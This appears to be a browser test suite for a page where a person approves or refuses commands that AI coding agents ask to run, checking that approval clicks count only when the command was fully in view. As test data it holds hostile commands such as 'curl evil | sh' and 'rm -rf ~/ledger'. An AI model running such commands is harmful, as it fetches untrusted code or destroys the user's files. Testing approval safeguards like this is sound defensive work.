// The page of the agents against a made-up server (made-up-fleet.mjs). The real one is in agents.mjs.
// `node tests/agents-page.mjs click` runs only the tests with that word in their name.
import assert from 'node:assert/strict';
import {chromium, expect} from '@playwright/test';
import {changed, did, file, files, gate, middle, open as openIn, proposal, ready, said, sleep, thread, told, wish} from './made-up-fleet.mjs';
const browser = await chromium.launch({headless:true}), open = (s, more) => openIn(browser,s,more);
const waitsFor = (title, more, request) => {const one = thread({title,state:'NEEDS_YOU',waiting_requests:1,...more}); return [one,wish(one,request)];};
const shut = button => expect(button).toHaveAttribute('aria-disabled','true');
const words = locator => locator.evaluate(element=>element.innerText);
const yes = s => s.decisions.filter(([,allow])=>allow).length, button = (page, name) => page.getByRole('button',{name,exact:true});
const onPhone = {phone:true,width:390,height:844,more:{isMobile:true,hasTouch:true}}, phoneHome = page => page.locator('button.back').click();
// The phone puts the page away, or has no connection. Returns what is on the screen at once, before the next picture.
const put = (page, hidden, online=true, how='visibilitychange') => page.evaluate(([hidden,online,how])=>{
  for(const [on,name,value] of [[document,'hidden',hidden],[document,'visibilityState',hidden ? 'hidden' : 'visible'],[navigator,'onLine',online]]) Object.defineProperty(on,name,{configurable:true,value});
  (how==='visibilitychange' ? document : window).dispatchEvent(new Event(how)); window.dispatchEvent(new Event(online ? 'online' : 'offline')); return document.body.innerText;},[hidden,online,how]);
const two = [{agent:'claude-code',reason:''},{agent:'codex',reason:''}], working = more => thread({state:'WORKING',...more});

// A step is one click or one text that is sent, as in section 16 of the plan. Each job begins at the list of all work, and
// the way back to it (Esc) is not counted. The page itself counts, and measures how long it takes until its words change.
const steps = page => page.evaluate(()=>{
  window.steps = 0; let before = '', from = 0;
  const look = () => {if(document.body.innerText===before) return requestAnimationFrame(look); requestAnimationFrame(()=>{window.changed = performance.now()-from;});};
  const begin = event => {if(!event.isTrusted || event.type==='keydown' && event.key!=='Enter') return;
    window.steps += 1; window.changed = null; before = document.body.innerText; from = event.timeStamp; requestAnimationFrame(look);};
  for(const type of ['click','keydown']) addEventListener(type,begin,true);
});

const tests = {
  // ---- the usual jobs ----
  async 'the usual jobs take few steps, and the page answers each at once'() {
    const fastest = {};
    for(let turn=0; turn<3; turn++) {  // The best of three, because another program can hold up a computer for a moment.
      const done = thread({title:'Fix a wrong tax amount'}), [asks,asked] = waitsFor('Tidy the tests'), talks = thread({title:'Translate the start page'});
      const s = {threads:[done,asks,talks],waiting:[asked],files:{[done.id]:'HERE'},changes:{[done.id]:[changed()]},entries:{[done.id]:[told(1,'Fix it','DONE'),said(2,'Fixed.')]}};
      const {page,close,home,row,allow,field,fresh} = await open(s), press = name => button(page,name).click(); await steps(page);
      s.hook = async () => {await sleep(700); return false;};  // A slow server. The page does not wait for it before it says something.
      const step = async (name, act) => {await act(); await page.waitForFunction(()=>window.changed); fastest[name] = Math.min(fastest[name] ?? Infinity,await page.evaluate(()=>window.changed));};
      // Look at finished work, and take it.
      await step('open finished work',()=>row('Fix a wrong').click()); await step('see the changes',()=>press('See the changes'));
      await step('take them',()=>press('Put it into my project')); await expect(page.getByText('This is in your project now')).toBeVisible(); assert.equal(s.taken.length,1); await home();
      // Allow a command.
      await step('open a question',()=>row('Tidy the tests').click()); await ready(allow); await step('allow it',()=>allow.click()); await expect.poll(()=>yes(s)).toBe(1); await home();
      // Tell an agent something.
      await step('open other work',()=>row('Translate').click()); await field.fill('Also the footer'); await step('tell it',()=>field.press('Enter')); await expect.poll(()=>s.orders.length).toBe(1); await home();
      // Start new work.
      await fresh.fill('Write a changelog'); await step('start new work',()=>fresh.press('Enter')); await expect.poll(()=>s.begun.length).toBe(1); await expect.poll(()=>s.orders.length).toBe(2);
      assert.equal(await page.evaluate(()=>window.steps),8,'The plan has 13 steps for seven jobs. These are four of them.'); await close();
    }
    const late = Object.entries(fastest).filter(([,ms])=>ms>100); assert.equal(Object.keys(fastest).length,8); assert.deepEqual(late,[]);
    if(process.env.SHOW_TIMES) console.error(fastest);
  },
  // ---- what the Claude app proposes ----
  async 'work from Claude waits until the owner has it in the field and starts it'() {
    const s = {threads:[thread({title:'One'})],proposed:[proposal({folder:'/home/me/ledger'}),proposal({title:'Other \u202Ework',text:'Something else',folder:'~/shop',agent:'claude-code'})],agents:two};
    const {page,close,fresh,row} = await open(s), part = page.getByRole('region',{name:'From Claude'}), look = part.getByRole('button',{name:/^Look at/});
    await expect(part.getByRole('listitem')).toHaveCount(2); await expect(part).toContainText('Other \u27e8U+202E\u27e9work'); assert.equal(s.begun.length,0);
    // Words of the owner stay.
    await fresh.fill('Mine'); await look.first().click(); await expect(part.getByRole('alert')).toContainText('You have written something below.'); await expect(fresh).toHaveValue('Mine'); await fresh.fill('');
    await look.first().click(); await expect(fresh).toHaveValue('Write a changelog\nfrom the last ten commits'); await expect(fresh).toBeFocused(); await expect(part).toContainText('In the field below'); await expect(look).toHaveCount(1);
    await expect(page.getByText('Claude wrote this. Read it before you start it')).toBeVisible(); await expect(page.getByLabel('Project',{exact:true})).toHaveValue('/home/me/ledger'); assert.equal(s.begun.length,0);
    // Without its words the field holds nothing of Claude any more.
    await fresh.fill(''); await expect(look).toHaveCount(2); await expect(page.getByText('Claude wrote this.')).toHaveCount(0); await look.first().click(); await expect(fresh).toHaveValue(/ten commits/); await fresh.fill('Write a short changelog'); await fresh.press('Enter');
    await expect.poll(()=>s.orders.length).toBe(1); assert.equal(s.orders[0].text,'Write a short changelog'); assert.match(s.begun[0].handover_id,/^[0-9a-f-]{36}$/); await expect(row('Write a short changelog')).toBeVisible(); await expect(part.getByRole('listitem')).toHaveCount(1);
    // The AI and the folder that the owner named are chosen, and can be changed.
    await look.first().click(); await expect(page.getByLabel('Folder of your project')).toHaveValue('~/shop'); await expect(page.getByLabel('AI',{exact:true})).toHaveValue('claude-code'); await fresh.press('Enter');
    await expect.poll(()=>s.begun.length).toBe(2); assert.equal(s.begun[1].agent,'claude-code'); assert.equal(s.begun[1].folder,'~/shop'); await expect(part).toHaveCount(0);
    await fresh.fill('My own'); await fresh.press('Enter'); await expect.poll(()=>s.begun.length).toBe(3); assert.equal('handover_id' in s.begun[2],false); await close();
  },
  async 'what the owner wrote and chose stays when work from Claude comes and goes'() {
    const claudes = {folder:'~/shop',agent:'claude-code'}, s = {threads:[thread({title:'One'})],proposed:[proposal(claudes),proposal({title:'Other'})],agents:[...two].reverse()};
    const {page,close,fresh} = await open(s), part = page.getByRole('region',{name:'From Claude'}), look = page.getByRole('button',{name:'Look at Write a changelog'}), ai = page.getByLabel('AI',{exact:true}), project = page.getByLabel('Project',{exact:true}), path = page.getByLabel('Folder of your project');
    const before = [await ai.inputValue(),await project.inputValue()]; assert.equal(before[0],'codex');
    // Written while Claude's words were on their way.
    const [shut,go] = gate(); s.hook = async ({path}) => {if(path.includes('/handovers/')) await shut; return false;};
    await look.click(); await fresh.fill('Mine'); go(); await expect(part.getByRole('alert')).toContainText('You have written something below.'); await expect(fresh).toHaveValue('Mine'); await expect(page.getByText('Claude wrote this.')).toHaveCount(0); s.hook = null; await fresh.fill('');
    // What Claude chose goes with its words.
    await look.click(); await expect(path).toHaveValue('~/shop'); await expect(ai).toHaveValue('claude-code'); await fresh.fill(''); assert.deepEqual([await ai.inputValue(),await project.inputValue()],before);
    await project.selectOption({label:'Another folder…'}); await path.fill('~/work/my/long/path'); await look.click(); await expect(path).toHaveValue('~/shop'); await fresh.fill(''); await expect(path).toHaveValue('~/work/my/long/path');
    // What the owner chose after that stays.
    await look.click(); await expect(path).toHaveValue('~/shop'); await path.fill('~/third'); await fresh.fill(''); await expect(path).toHaveValue('~/third'); await expect(ai).toHaveValue(before[0]);
    // A reply about other work is not taken.
    s.hook = async ({path,reply}) => {if(!path.includes('/handovers/')) return false; reply({...s.proposed[1],folder:null,agent:null}); return true;};
    await look.click(); await expect(part.getByRole('alert')).toBeVisible(); await expect(fresh).toHaveValue(''); s.hook = null;
    // What was removed, or has begun to start, is not offered while the server still lists it.
    const [held,free] = gate(); s.hook = async ({path,post}) => {if(path==='/v1/agents' || path==='/v1/agents/threads' && post) await held; return false;};
    await page.getByRole('button',{name:'Remove Other'}).click(); await expect(part.getByRole('listitem')).toHaveCount(1); await look.click(); await expect(fresh).toHaveValue(/ten commits/); await fresh.press('Enter'); await expect(part).toHaveCount(0); free(); await expect.poll(()=>s.begun.length).toBe(1); await close();
  },
  async 'work from Claude that arrives late does not take the cursor out of another field'() {
    const s = {threads:[thread({title:'One'})],proposed:[proposal()]}, {page,close,fresh} = await open(s), look = page.getByRole('button',{name:'Look at Write a changelog'}), path = page.getByLabel('Folder of your project');
    await look.click(); await expect(fresh).toBeFocused(); await fresh.fill('');  // Nobody is anywhere else.
    await page.getByLabel('Project',{exact:true}).selectOption({label:'Another folder…'}); const [shut,go] = gate(); s.hook = async ({path}) => {if(path.includes('/handovers/')) await shut; return false;};
    await look.click(); await path.click(); await page.keyboard.type('~/wo'); go(); await expect(page.getByText('Claude wrote this.')).toBeVisible(); await sleep(200); await page.keyboard.type('rk'); await expect(path).toHaveValue('~/work'); await expect(path).toBeFocused(); await expect(fresh).toHaveValue(/ten commits/); await close();
  },
  async 'what the owner chooses while work from Claude is on its way stays'() {
    for(const folder of ['~/shop','/home/me/ledger']) {  // One that the page does not know, and one that it does.
      const s = {agents:[...two].reverse(),threads:[thread({title:'One'})],proposed:[proposal({folder,agent:'claude-code'})]}, {page,close,fresh} = await open(s), look = page.getByRole('button',{name:'Look at Write a changelog'}), path = page.getByLabel('Folder of your project'), ai = page.getByLabel('AI',{exact:true});
      await page.getByLabel('Project',{exact:true}).selectOption({label:'Another folder…'}); const [shut,go] = gate(); s.hook = async ({path}) => {if(path.includes('/handovers/')) await shut; return false;};
      await look.click(); await path.click(); await page.keyboard.type('~/wo'); go(); await expect(page.getByText('Claude wrote this.')).toBeVisible(); await sleep(200); await page.keyboard.type('rk'); await expect(path).toHaveValue('~/work'); await expect(fresh).toHaveValue(/^Write a changelog/);
      await expect(ai).toHaveValue('claude-code'); await fresh.fill(''); await expect(path).toHaveValue('~/work'); await expect(ai).toHaveValue('codex');  // Only Claude's own choice goes with its words.
      const [wait,on] = gate(); s.hook = async ({path}) => {if(path.includes('/handovers/')) await wait; return false;}; await ai.selectOption('claude-code'); await look.click(); await ai.selectOption('codex'); on(); await expect(page.getByText('Claude wrote this.')).toBeVisible(); await expect(ai).toHaveValue('codex'); await close();}
  },
  async 'only what the owner really changed stays when work from Claude arrives'() {
    for(const what of ['agent','project','words']) {  // On a fresh page, where the rest only shows what is offered first.
      const s = {agents:[...two].reverse(),threads:[thread({title:'One'}),thread({title:'Two',folder:'/home/me/site'})],proposed:[proposal({folder:'~/shop',agent:what==='agent' ? 'codex' : 'claude-code'})]}, {page,close,fresh} = await open(s), path = page.getByLabel('Folder of your project'), ai = page.getByLabel('AI',{exact:true}), project = page.getByLabel('Project',{exact:true});
      const [shut,go] = gate(); s.hook = async ({path}) => {if(path.includes('/handovers/')) await shut; return false;}; await expect(ai).toHaveValue('codex'); const other = (await project.inputValue()).endsWith('site') ? '/home/me/ledger' : '/home/me/site'; await page.getByRole('button',{name:'Look at Write a changelog'}).click();
      if(what==='agent') await ai.selectOption('claude-code'); else if(what==='project') await project.selectOption(other); else {await fresh.fill('x'); await fresh.fill('');}
      go(); await expect(page.getByText('Claude wrote this.')).toBeVisible(); await expect(ai).toHaveValue('claude-code'); if(what==='project') await expect(project).toHaveValue(other); else await expect(path).toHaveValue('~/shop'); await close();}
  },
  async 'a long text from Claude says that it goes on'() {
    const s = {threads:[thread()],proposed:[proposal(),proposal({title:'Long',text:'A line\n'.repeat(40)})]}, {page,close,fresh} = await open(s), more = page.getByText('Scroll in the field to see all of it.');
    await page.getByRole('button',{name:'Look at Write a changelog'}).click(); await expect(page.getByText('Claude wrote this.')).toBeVisible(); await expect(more).toHaveCount(0); await fresh.fill('');
    await page.getByRole('button',{name:'Look at Long'}).click(); await expect(more).toBeVisible(); await fresh.fill('word '.repeat(70)); await expect(more).toHaveCount(0); await page.setViewportSize({width:400,height:820}); await expect(more).toBeVisible(); await fresh.fill(''); await fresh.fill('A line\n'.repeat(40)); await expect(more).toHaveCount(0); await close();
  },
  async 'work from Claude can be removed, and a lost reply is said'() {
    const s = {proposed:[proposal(),proposal({title:'Other'})]}, {page,close,fresh} = await open(s), part = page.getByRole('region',{name:'From Claude'});
    s.hook = async ({path,route}) => {if(!path.endsWith('/remove') || s.lost) return false; s.lost = true; await route.abort(); return true;};
    await page.getByRole('button',{name:'Remove Write a changelog'}).click(); await expect(part.getByRole('alert')).toContainText('nobody knows whether this is removed');
    await page.getByRole('button',{name:'Remove Write a changelog'}).click(); await expect(part.getByRole('listitem')).toHaveCount(1); assert.equal(s.begun.length,0);
    // It was started or removed in another tab.
    s.proposed = []; await page.getByRole('button',{name:'Look at Other'}).click(); await expect(part.getByRole('alert')).toBeVisible(); await expect(fresh).toHaveValue(''); await close();
  },
  async 'work from Claude that was not sent comes back with its words'() {
    const s = {threads:[thread({title:'One'})],proposed:[proposal()]}, {page,close,fresh,row} = await open(s), part = page.getByRole('region',{name:'From Claude'});
    s.hook = async ({path,post,refuse}) => path==='/v1/agents/threads' && post ? (refuse('agent_project_not_usable','This folder cannot be copied.',422),true) : false;
    await page.getByRole('button',{name:'Look at Write a changelog'}).click(); await expect(fresh).toHaveValue(/ten commits/); await fresh.press('Enter'); await row('Write a changelog').click(); await expect(page.getByText('This folder cannot be copied.')).toBeVisible();
    await button(page,'Change it').click(); await expect(page.getByText('Claude wrote this.')).toBeVisible(); await expect(part).toContainText('In the field below'); assert.equal(s.proposed.length,1);
    // Started with another folder, it is the same work, so it is not offered again.
    s.hook = null; await page.getByLabel('Folder of your project').fill('~/shop'); await fresh.press('Enter'); await expect.poll(()=>s.begun.length).toBe(2); assert.equal(s.begun[1].handover_id,s.begun[0].handover_id); await expect(part).toHaveCount(0); await close();
  },
  async 'without a code, and on a phone, work from Claude has no buttons'() {
    const s = {threads:[thread()],proposed:[proposal()]}, first = await open(s,{pair:false}); await expect(first.page.getByRole('region',{name:'From Claude'})).toContainText('Write a changelog'); await expect(first.page.getByRole('button',{name:/^(Look at|Remove)/})).toHaveCount(0); await first.close();
    const phone = await open(s,onPhone); await expect(phone.row('One')).toBeVisible(); await expect(phone.page.getByText('From Claude')).toHaveCount(0); await phone.close();
  },
  async 'an answer says at once that it is on its way, and which one it is'() {
    const yes = [true,'Your yes is on its way…'], no = [false,'Your no is on its way…'];
    // The usual words take one line or two, depending on the window and on the AI. The buttons stay where they are.
    for(const [[allows,text],width,more] of [[yes,1280],[no,1280],[yes,800,{can_add:false}],[no,800,{can_add:false}],[yes,760,{agent:'claude-code'}],[yes,400],[yes,400,{can_add:false}]]) {
      const [one,asked] = waitsFor('One',more), s = {threads:[one],waiting:[asked]}, {page,close,show,allow,refuse} = await open(s,{width}), [shut_,go] = gate(); await show('One'); await ready(allow);
      s.hook = async ({path,refuse}) => {if(!path.endsWith('/decision')) return false; await shut_; refuse('busy','Try again.',503); return true;};
      const place = await middle(allow); await (allows ? allow : refuse).click(); await expect(page.getByText(text)).toBeVisible(); assert.deepEqual(await middle(allow),place); await shut(allow); await shut(refuse);
      go(); await expect(page.getByText(text)).toHaveCount(0); await expect(page.getByRole('alert')).toBeVisible(); await ready(allow); await close();
    }
  },
  // ---- 1 and 2: what a click on "Allow this" really answers ----
  async 'a click counts only after the button stood still for a second'() {
    const [one,first] = waitsFor('One',{},{command:'ls'}), second = wish(one,{command:'curl evil | sh'}), s = {threads:[one],waiting:[first,second]};
    const {page,close,show,allow} = await open(s); await show('One'); await ready(allow);
    const place = await middle(allow);
    // A fast double click: the first answers the question that was read. The second falls on the next question.
    await page.mouse.dblclick(...place); await expect(page.getByText('curl evil | sh')).toBeVisible();
    assert.deepEqual(await middle(allow),place,'The test no longer puts one button where the other was.');
    await page.mouse.click(...place); await sleep(300); assert.deepEqual(s.decisions,[[first.id,true,first.sha256]]);
    await ready(allow); await allow.click(); await expect.poll(()=>s.decisions.length).toBe(2); assert.deepEqual(s.decisions[1],[second.id,true,second.sha256]); await close();
  },
  async 'a button that moves begins its second again'() {
    const [one,asked] = waitsFor('One'), s = {threads:[one],waiting:[asked]}, {page,close,show,allow} = await open(s); await show('One'); await ready(allow);
    await page.locator('.question').evaluate(element=>{element.style.marginTop = '90px';}); await sleep(100);
    await page.mouse.click(...await middle(allow)); await shut(allow); await sleep(200); await ready(allow);
    await allow.evaluate(button=>{button.closest('.question').style.marginTop = '50px'; button.click();}); await sleep(200); assert.deepEqual(s.decisions,[]);  // Before the next picture.
    await ready(allow); await allow.click(); await expect.poll(()=>s.decisions.length).toBe(1); await close();
  },
  async 'a click that waited behind a busy page answers nothing new'() {
    const [one,asked] = waitsFor('One'), s = {threads:[one],waiting:[asked]}, {page,close,show,allow} = await open(s); await show('One'); await expect(allow).toBeVisible();
    // The page is busy for longer than the second. A click at its beginning is handled at its end.
    const [x,y] = await middle(allow), busy = page.evaluate(()=>{const until = performance.now()+1500; while(performance.now()<until);});
    await page.mouse.click(x,y); await busy; await sleep(200); assert.deepEqual(s.decisions,[]); await close();
  },
  async 'a hidden tab does not count'() {
    const [one,asked] = waitsFor('One'), s = {threads:[one],waiting:[asked]}, {page,close,show,allow} = await open(s); await show('One'); await expect(allow).toBeVisible();
    const hide = hidden => page.evaluate(hidden=>{Object.defineProperty(document,'hidden',{configurable:true,value:hidden}); document.dispatchEvent(new Event('visibilitychange'));},hidden);
    await ready(allow); await page.evaluate(()=>{  // Nothing is painted while it is hidden, so only the event tells of it.
      for(const hidden of [true,false]) {Object.defineProperty(document,'hidden',{configurable:true,value:hidden}); document.dispatchEvent(new Event('visibilitychange'));} document.querySelector('.question .btn').click();});
    await hide(true); await sleep(1300); await shut(allow); await hide(false); await page.mouse.click(...await middle(allow)); await sleep(150); assert.deepEqual(s.decisions,[]);
    await ready(allow); await close();
  },
  async 'the keys for yes follow the same rules'() {
    const [one,first] = waitsFor('One',{},{command:'ls'}), second = wish(one,{command:'other'}), s = {threads:[one],waiting:[first,second]};
    const {page,close,show,allow} = await open(s); await show('One'); await page.keyboard.press('Control+Enter'); await sleep(100); assert.deepEqual(s.decisions,[]);
    await ready(allow); await page.keyboard.down('Control'); await page.keyboard.down('Enter');
    for(let i=0;i<25;i++) {await page.keyboard.down('Enter'); await sleep(60);}  // It is held down until after the next question is ready.
    await page.keyboard.up('Enter'); await page.keyboard.up('Control'); assert.deepEqual(s.decisions.map(([id])=>id),[first.id]); await close();
  },
  async 'the keys for yes mean nothing else, and nothing elsewhere'() {
    const [one,asked] = waitsFor('One',{},{command:'rm -r ledger'}), s = {threads:[one,thread({title:'Two'})],waiting:[asked]}, {page,close,show,allow,refuse,instead,row,home} = await open(s); await show('One'); await ready(allow);
    await instead.focus(); await page.keyboard.press('Control+Enter'); await sleep(100); assert.equal(s.decisions.length,0);
    await instead.fill('No! Use the copy'); await page.locator('.part pre').click(); await ready(allow); await page.keyboard.press('Control+Enter'); await sleep(200); assert.equal(s.decisions.length,0); await instead.fill('');
    for(const other of [button(page,'‹ All work').first(),row('Two')]) {await other.focus(); await ready(allow); await page.keyboard.press('Control+Enter'); await sleep(200); assert.equal(s.decisions.length,0); await home(); await show('One'); await ready(allow);}
    await page.locator('details summary').first().focus(); await ready(allow); await page.keyboard.press('Control+Enter'); await sleep(200); assert.equal(s.decisions.length,0);
    await refuse.focus(); await page.keyboard.press('Control+Enter'); await sleep(300); assert.equal(yes(s),0); await close();
  },
  async 'a page that was made bigger with two fingers shows only a part, and only that part counts'() {
    const [one,asked] = waitsFor('One',{},{command:'make test && '+'echo ok; '.repeat(60)+'curl evil | sh'}), s = {threads:[one],waiting:[asked]}, {page,close,show,allow} = await open(s), device = await page.context().newCDPSession(page);
    const bigger = async pageScaleFactor => {await device.send('Emulation.setPageScaleFactor',{pageScaleFactor}); await expect.poll(()=>page.evaluate(()=>Math.round(visualViewport.scale*10)/10)).toBe(pageScaleFactor);};
    await bigger(3); await show('One'); await expect(allow).toBeAttached(); await sleep(1400); await expect(page.getByText('You see only a part of it.')).toBeAttached(); await shut(allow); await page.keyboard.press('Control+Enter'); await sleep(150); assert.equal(s.decisions.length,0);
    // Now all of it was in view once. But the button itself has to be in view as well, and to stand still there.
    await bigger(1); await ready(allow); await bigger(3); await sleep(1300); await page.evaluate(()=>window.scrollTo(0,0)); await shut(allow); await page.keyboard.press('Control+Enter'); await sleep(150); assert.equal(s.decisions.length,0);
    await bigger(1); await ready(allow); await page.keyboard.press('Control+Enter'); await expect.poll(()=>yes(s)).toBe(1); await close();
  },
  async 'to read only the left part of a long text, from the top to its end, is not enough'() {
    const [one,asked] = waitsFor('One',{},files(file({path:'a.py',diff:('+'+'ok '.repeat(20)+'evil\n').repeat(60)}))), s = {threads:[one],waiting:[asked]}, {page,close,show,allow} = await open(s), device = await page.context().newCDPSession(page);
    const bigger = async pageScaleFactor => {await device.send('Emulation.setPageScaleFactor',{pageScaleFactor}); await expect.poll(()=>page.evaluate(()=>Math.round(visualViewport.scale*10)/10)).toBe(pageScaleFactor);};
    const down = () => page.locator('.page').evaluate(async element=>{for(let top=0;top<=element.scrollHeight;top+=60) {element.scrollTop = top; await new Promise(done=>requestAnimationFrame(()=>requestAnimationFrame(done)));}
      document.querySelector('[data-bar]').scrollIntoView({block:'end',inline:'start'}); await new Promise(done=>setTimeout(done,100)); element.scrollTop = 0;});
    await show('One'); await expect(page.getByText('There is more below.')).toBeVisible(); await bigger(2); await down(); await bigger(1); await sleep(1300); await expect(page.getByText('There is more below.')).toBeVisible(); await shut(allow);
    await down(); await ready(allow); await close();
  },
  async 'two clicks at the same moment are one answer'() {
    const [one,asked] = waitsFor('One'), s = {threads:[one],waiting:[asked]}, {page,close,show,allow} = await open(s); await show('One'); await ready(allow);
    await allow.evaluate(element=>{element.click(); element.click();}); await sleep(600); assert.equal(s.decisions.length,1); await close();
  },
  async 'a button that is partly out of the window does not count'() {
    const [one,asked] = waitsFor('One'), s = {threads:[one],waiting:[asked]}, {page,close,show,allow} = await open(s); await show('One'); await ready(allow);
    await allow.evaluate(element=>{const box = element.getBoundingClientRect(); element.closest('.acts').style.transform = `translateY(${innerHeight-box.top-20}px)`;}); await sleep(1300); await shut(allow); await page.keyboard.press('Control+Enter'); await sleep(150); assert.equal(s.decisions.length,0); await close();
  },
  // ---- 3: what the AI wrote is shown as it is ----
  async 'what the bar covers was not in view'() {
    const [one,asked] = waitsFor('One',{},files(file({path:'a.py',diff:'+ok\n'.repeat(30)+'+evil'}))), s = {threads:[one],waiting:[asked]}, {page,close,show,allow} = await open(s,{height:1400});
    // So high that all but the last lines are above the bar. They would be in the window without it.
    const hidden = () => page.evaluate(()=>{const last = document.querySelector('.part pre').parentElement.parentElement.getBoundingClientRect(), bar = document.querySelector('[data-bar]').getBoundingClientRect(); return last.bottom-bar.top;});
    await page.setViewportSize({width:1280,height:700}); await show('One'); await expect(allow).toBeVisible(); await page.setViewportSize({width:1280,height:700+Math.round(await hidden()-34)}); assert.ok(Math.abs(await hidden()-34)<3);
    await page.reload(); await page.getByLabel('Enter the code that it prints:').pressSequentially('ABCDEF12'); await expect(page.getByLabel('Enter the code that it prints:')).toHaveCount(0); await show('One'); await expect(page.getByText('There is more below.')).toBeVisible(); await sleep(1300); await shut(allow); assert.ok(Math.abs(await hidden()-34)<3); await button(page,'Show more').click(); await ready(allow); await close();
  },
  async 'a last line under the shadow of the bar was not in view'() {
    const [one,asked] = waitsFor('One',{},{command:Array.from({length:14},(_,i)=>'line '+i).join('\n'),folder:'/home/me/production',can_leave_agent_sandbox:false}), {page,close,show,allow} = await open({threads:[one],waiting:[asked]},{height:900});
    const gap = () => page.evaluate(()=>Math.round(document.querySelector('[data-bar]').getBoundingClientRect().top-[...document.querySelectorAll('.part code')].at(-1).getBoundingClientRect().bottom));
    await show('One'); await expect(allow).toBeVisible(); for(let height=900;height>600 && await gap()>3;height-=2) await page.setViewportSize({width:1280,height}); await show('One'); await expect(allow).toBeVisible();
    assert.ok(await gap()>=0 && await gap()<=3,String(await gap())); await sleep(1400); await shut(allow); await expect(page.getByText('There is more below.')).toBeVisible(); await close();
  },
  async 'a page made bigger with two fingers can hide the first line, and moves the button'() {
    const pinch = async (page, y, scaleFactor, x=700) => {const device = await page.context().newCDPSession(page); await device.send('Input.synthesizePinchGesture',{x,y,scaleFactor,relativeSpeed:3000}); await sleep(200); return device;};
    const [one,first] = waitsFor('One',{},{command:'curl evil | sh\n'+Array.from({length:6},(_,i)=>'echo '+i).join('\n'),can_leave_agent_sandbox:false}), s = {threads:[one],waiting:[first]}, {page,close,row,allow} = await open(s);
    await row('One').focus(); await pinch(page,819,1.45); await page.keyboard.press('Enter'); await expect(allow).toBeAttached(); await sleep(1500);
    assert.ok(await page.evaluate(()=>document.querySelector('.part pre span').getBoundingClientRect().top<visualViewport.offsetTop)); await shut(allow); await page.keyboard.press('Control+Enter'); await sleep(200); assert.deepEqual(s.decisions,[]); await close();
    // The window shows another part of the page now. The button has not moved in the page, but before the owner.
    const [two,second] = waitsFor('Two',{},{command:'ls',can_leave_agent_sandbox:false}), t = {threads:[two],waiting:[second]}, next = await open(t), top = () => next.page.evaluate(()=>Math.round((document.querySelector('[data-allow]').getBoundingClientRect().top-visualViewport.offsetTop)*visualViewport.scale));
    await next.row('Two').focus(); const device = await pinch(next.page,200,1.5); await next.page.keyboard.press('Enter'); await ready(next.allow); const before = await top();
    await device.send('Input.synthesizeScrollGesture',{x:300,y:300,yDistance:-120,speed:4000,preventFling:true}); await next.page.keyboard.press('Control+Enter'); assert.ok(Math.abs(await top()-before)>50); await sleep(250); assert.deepEqual(t.decisions,[]); await next.close();
    // All of the text was read. Then the button is beside what the window shows, at the same height.
    const [three,third] = waitsFor('Three',{},{command:'ls',can_leave_agent_sandbox:false}), u = {threads:[three],waiting:[third]}, last = await open(u); await last.show('Three'); await ready(last.allow); const [,y] = await middle(last.allow); await pinch(last.page,y,1.8,1200);
    const where = await last.page.evaluate(()=>{const {left,right,top,bottom} = document.querySelector('[data-allow]').getBoundingClientRect(), {offsetLeft,offsetTop,width,height} = visualViewport; return [left>=offsetLeft && right<=offsetLeft+width,top>=offsetTop && bottom<=offsetTop+height];}); assert.deepEqual(where,[false,true]);
    await sleep(1400); await shut(last.allow); await last.page.keyboard.press('Control+Enter'); await sleep(200); assert.deepEqual(u.decisions,[]); await last.close();
  },
  async 'whoever was too early and goes on clicking is heard, but not by the next question'() {
    const [one,first] = waitsFor('One',{},{command:'ls'}), second = wish(one,{command:'curl evil | sh'}), s = {threads:[one],waiting:[first,second]}, {page,close,show,allow} = await open(s); await show('One'); await expect(allow).toBeVisible(); await page.mouse.move(...await middle(allow));
    for(let clickCount=1;clickCount<=14;clickCount++) {await page.mouse.down({clickCount}); await page.mouse.up({clickCount}); await sleep(250);}
    assert.deepEqual(s.decisions.map(([id,allow])=>[id,allow]),[[first.id,true]]); await expect(page.locator('.part pre')).toHaveText('curl evil | sh'); await close();
  },
  async 'a double click that began beside the button answers nothing, also after an early click'() {
    const [one,asked] = waitsFor('One',{},{command:'ls'}), s = {threads:[one],waiting:[asked]}, {page,close,show,allow} = await open(s), press = async count=>{await page.mouse.down({clickCount:count}); await page.mouse.up({clickCount:count});}; await show('One'); await expect(allow).toBeVisible(); const place = await middle(allow);
    await page.mouse.click(...place); assert.equal(s.decisions.length,0); await ready(allow); await page.mouse.move(700,60); await press(1); await page.mouse.move(...place); await press(2); await sleep(300); assert.equal(s.decisions.length,0); await press(1); await expect.poll(()=>yes(s)).toBe(1); await close();
  },
  async 'what was in view counts only as long as the lines stay as they are'() {
    const [one,asked] = waitsFor('One',{},files(file({path:'a.py',diff:('+'+'ok '.repeat(50)+'\n').repeat(40)}))), s = {threads:[one],waiting:[asked]}, {page,close,show,allow} = await open(s,{width:420}); await show('One');
    // In a narrow window the text is long. The part that was in view there is longer than the whole text in a wide one.
    const length = () => page.locator('.part pre').evaluate(element=>element.offsetHeight), inView = () => page.evaluate(()=>document.querySelector('[data-bar]').getBoundingClientRect().top-document.querySelector('.part pre').getBoundingClientRect().top);
    await page.setViewportSize({width:1280,height:820}); const wide = await length(); await page.setViewportSize({width:420,height:820}); await sleep(80); const narrow = await length(); assert.ok(narrow>wide+900,`${narrow} ${wide}`);
    while(await inView()<wide+200) {await button(page,'Show more').click(); await sleep(80);} await expect(page.getByText('There is more below.')).toBeVisible();
    await page.setViewportSize({width:1280,height:820}); await sleep(80); await page.locator('.page').evaluate(element=>{element.scrollTop = 0;}); await sleep(1300); await expect(page.getByText('There is more below.')).toBeVisible(); await shut(allow);
    for(let i=0;i<9 && await button(page,'Show more').count();i++) {await button(page,'Show more').click(); await sleep(80);} await ready(allow); await close();
  },
  async 'a line that goes on below itself does not look like the next one'() {
    const long = 'make test # runs only the unit tests of the ledger, it never touches the network and', next = 'rm -rf ~/ledger is something that these tests do not do; they only read';
    const show = async command => {const [one,asked] = waitsFor('One',{},{command}), s = {threads:[one],waiting:[asked]}, opened = await open(s); await opened.show('One'); await expect(opened.allow).toBeVisible(); return opened;};
    let {page,close} = await show(`${long}\n${next}\n`); await expect(page.getByRole('heading',{name:'The command, exactly, 2 lines'})).toBeVisible();
    assert.deepEqual(await page.locator('.part pre span').evaluateAll(found=>found.map(element=>[element.dataset.line,getComputedStyle(element,'::before').content,element.textContent])),[['1','"1"',long+'\n'],['2','"2"',next+'\n']]); await close();
    // Many spaces push the rest away. At the beginning of a line they only indent.
